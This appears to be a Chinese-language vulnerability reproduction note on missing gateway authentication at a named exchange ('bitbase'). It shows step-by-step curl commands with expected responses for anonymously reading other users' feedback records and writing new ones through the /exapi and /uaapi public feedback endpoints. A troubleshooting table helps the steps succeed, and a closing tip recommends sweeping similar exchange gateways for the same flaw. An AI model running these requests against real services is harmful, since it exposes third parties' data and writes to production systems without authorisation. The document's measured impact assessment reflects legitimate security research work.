# bitbase /exapi|/uaapi user/public/feedback/my 未鉴权读取他人反馈记录

## 前置条件

- 目标域 443 可达（交易所移动端网关，public 命名空间）。
- 零账号、零 Cookie、零 Authorization/token。
- 执行机挂系统代理时加 `--noproxy '*'`，否则 multipart/JSON 会被中间层改写，容易出假 200/假空列表。
- 只需一个普通浏览器 UA；`client-code` 头完全可自造（无签名、无时间戳、无绑定校验）。

## 背景判定

网关鉴权只覆盖 `/private/**`：

- `/exapi/...`、`/uaapi/...` 的 `/user/public/**` 直接进后端；
- 同名路径在 `/acapi/...` 下会返回 `{"code":401,"msg":"Token expire."}`。

`/acapi` 的 401 是最重要的对照——它证明**接口本身是有鉴权的**，问题出在移动网关没有把拦截规则覆盖到 public 命名空间，属于网关鉴权配置缺失，而非"设计上就该公开"。

## 步骤 1：零凭据读取（命中判据）

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=https://<TARGET>

curl -sS -4 --noproxy '*' -A "$UA" -D - \
  "$H/exapi/user/public/feedback/my"
```

期望：

```http
HTTP/2 200
content-type: application/json
```

```json
{"code":200,"msg":"Success.",
 "data":{"records":[
   {"id":2272717226,"businessScenarioCode":"GENERAL","problemCategoryCode":"GENERAL",
    "title":"General-General","submitTime":"2026-11-03 03:56",
    "summary":"<别人的反馈摘要>"}
 ],"current":1,"size":10,"total":5,"pages":1}}
```

命中判据：**请求里没有任何身份凭据，`total > 0` 且 records 里有不属于自己的记录**。
`/uaapi/user/public/feedback/my` 是同一接口的另一个可用前缀，可交叉复核。

## 步骤 2：分桶对照（证明不是"公共数据"）

```bash
# 换一个随手构造的 client-code
curl -sS -4 --noproxy '*' -A "$UA" \
  -H 'client-code: 1794900000000000000' \
  "$H/exapi/user/public/feedback/my"
# → {"code":200,"data":{"records":[],"current":1,"size":10,"total":0,"pages":0}}
```

- 省略 client-code / 传空值 → 落到共享"空桶"，读到别人的记录；
- 传任意非空 client-code → 读到该桶的记录（通常为空）。

即：服务端**只按 client-code 分桶，不按真实身份鉴权**，而 client-code 是客户端完全可控的。

补充阴性对照：加 `userId` / `uid` / `customerId` / `accountId` 参数不影响结果，说明没有按真实身份做过滤。

## 步骤 3：匿名写入 + 回读闭环

```bash
CC=1794962100000000009   # 自造，任意 19 位数字

curl -sS -4 --noproxy '*' -A "$UA" -X POST \
  -H 'Content-Type: application/json' -H "client-code: $CC" \
  "$H/exapi/user/public/feedback/submit" \
  -d '{"businessScenarioCode":"GENERAL","problemCategoryCode":"GENERAL",
       "title":"General-General","summary":"ARTX909-inputlayer-marker"}'
# → {"code":200,"msg":"Success.","data":{"feedbackId":2354886000,
#      "ticketNo":"FB-20261118-0036","submitTime":"2026-11-18 00:34:53"}}

curl -sS -4 --noproxy '*' -A "$UA" -H "client-code: $CC" \
  "$H/exapi/user/public/feedback/my"
# → {"code":200,"data":{"records":[{"id":2354886000,...,"summary":"ARTX909-inputlayer-marker"}],"total":1}}
```

`ticketNo` 形如 `FB-<YYYYMMDD>-<4位>`,为按天顺序编号，可作为写入量与时间点的旁证。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 401 / `Token expire.` | 打到了 `/acapi` 前缀（那是正常鉴权的入口），换 `/exapi` 或 `/uaapi` |
| 200 但 total=0 | 显式带了某个 client-code 头，把它删掉或置空才会落到共享桶 |
| 200 但 body 是边缘拦截页 | 走了本机代理，加 `--noproxy '*'` 或换可控出口 |
| 404 | 路径大小写/前缀不对；确认是 `/user/public/feedback/my` 而非 `/private/` 变体 |
| records 里全是测试/标记数据 | 说明命中的是测试期共享桶，不代表一定能读到真实用户数据，定级要保守 |

## 影响边界（如实）

- 已确认：匿名可读共享空桶中的**其他提交者**记录（标题、摘要、业务场景、提交时间、内部 id），匿名可写并回读。
- 未确认：绑定真实账号的用户反馈数据。若真实用户经不带 client-code 头的通道提交，其反馈内容会落进同一个共享桶，从而可被任意匿名请求读到。
- 因此按 unauthorized / medium 记录，不夸大为"全量用户 PII 泄露"。

## 相关

同一 public 命名空间下的 `feedback/upload` 也是零鉴权（会把图片写入生产对象存储并由 CDN 公网托管），见知识库条目 `bitbase-exapi-feedback-upload-anon-s3-cdn-hosting`。两个点合起来说明：**该网关 public 命名空间的整体放行面，比单个接口更大**，遇到同类交易所移动网关（/exapi、/uaapi、/mapi 等 public 前缀）应把同命名空间下的 user 级接口全量过一遍 401/200 对照。